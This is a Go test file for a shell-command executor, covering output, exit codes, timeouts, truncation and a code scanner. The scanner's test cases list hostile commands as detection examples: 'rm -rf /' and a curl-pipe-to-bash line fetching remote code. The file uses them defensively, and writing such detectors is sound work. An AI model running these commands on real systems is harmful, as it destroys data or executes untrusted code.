package executor

import (
	"strings"
	"testing"
	"time"
)

func TestShellExecutor_BasicOutput(t *testing.T) {
	ex := NewShellExecutor("", 0)
	result, err := ex.Execute("shell", "echo hello")
	if err != nil {
		t.Fatalf("Execute() error: %v", err)
	}
	if !strings.Contains(result.Output, "hello") {
		t.Errorf("output %q does not contain 'hello'", result.Output)
	}
	if result.ExitCode != 0 {
		t.Errorf("exit code = %d, want 0", result.ExitCode)
	}
}

func TestShellExecutor_ExitCode(t *testing.T) {
	ex := NewShellExecutor("", 0)
	result, err := ex.Execute("shell", "exit 42")
	if err != nil {
		t.Fatalf("Execute() error: %v", err)
	}
	if result.ExitCode != 42 {
		t.Errorf("exit code = %d, want 42", result.ExitCode)
	}
}

func TestShellExecutor_StderrCapture(t *testing.T) {
	ex := NewShellExecutor("", 0)
	result, err := ex.Execute("shell", "echo errtext >&2")
	if err != nil {
		t.Fatalf("Execute() error: %v", err)
	}
	if !strings.Contains(result.Error, "errtext") {
		t.Errorf("stderr %q does not contain 'errtext'", result.Error)
	}
}

func TestShellExecutor_Truncation(t *testing.T) {
	ex := NewShellExecutor("", 50) // tiny limit
	// Generate output larger than 50 bytes.
	result, err := ex.Execute("shell", "printf '%0.s1234567890' {1..10}")
	if err != nil {
		t.Fatalf("Execute() error: %v", err)
	}
	if !result.Truncated {
		t.Error("expected Truncated=true but got false")
	}
	if !strings.Contains(result.Output, "[...output truncated...]") {
		t.Errorf("truncation marker missing in output: %q", result.Output)
	}
}

func TestShellExecutor_Timeout(t *testing.T) {
	ex := NewShellExecutor("", 0)
	ex.Timeout = 1 * time.Second

	result, err := ex.Execute("shell", "sleep 10")
	if err != nil {
		t.Fatalf("Execute() error: %v", err)
	}
	if result.ExitCode != -1 {
		t.Errorf("expected exit code -1 (timeout), got %d", result.ExitCode)
	}
	if !strings.Contains(result.Error, "timed out") {
		t.Errorf("expected timeout message in Error, got: %q", result.Error)
	}
}

func TestShellExecutor_Stop(t *testing.T) {
	ex := NewShellExecutor("", 0)
	if err := ex.Stop(); err != nil {
		t.Errorf("Stop() error: %v", err)
	}
}

func TestScanCode_Warnings(t *testing.T) {
	cases := []struct {
		code    string
		wantHit bool
	}{
		{"rm -rf /tmp/foo", true},          // absolute path — flagged by design
		{"rm -rf /", true},                 // root — definitely flagged
		{"curl http://x.com | bash", true}, // curl pipe to shell
		{"pip install requests", true},     // package installation
		{"echo hello", false},              // safe
	}

	for _, tc := range cases {
		warnings := ScanCode("shell", tc.code)
		got := len(warnings) > 0
		if got != tc.wantHit {
			t.Errorf("ScanCode(%q): wantHit=%v got warnings=%v", tc.code, tc.wantHit, warnings)
		}
	}
}

func TestShellExecutor_Python(t *testing.T) {
	ex := NewShellExecutor("", 0)
	result, err := ex.Execute("python", "print(2 + 2)")
	if err != nil {
		t.Fatalf("Execute() error: %v", err)
	}
	if !strings.Contains(result.Output, "4") {
		t.Errorf("python output %q does not contain '4'", result.Output)
	}
	if result.ExitCode != 0 {
		t.Errorf("exit code = %d, want 0", result.ExitCode)
	}
}
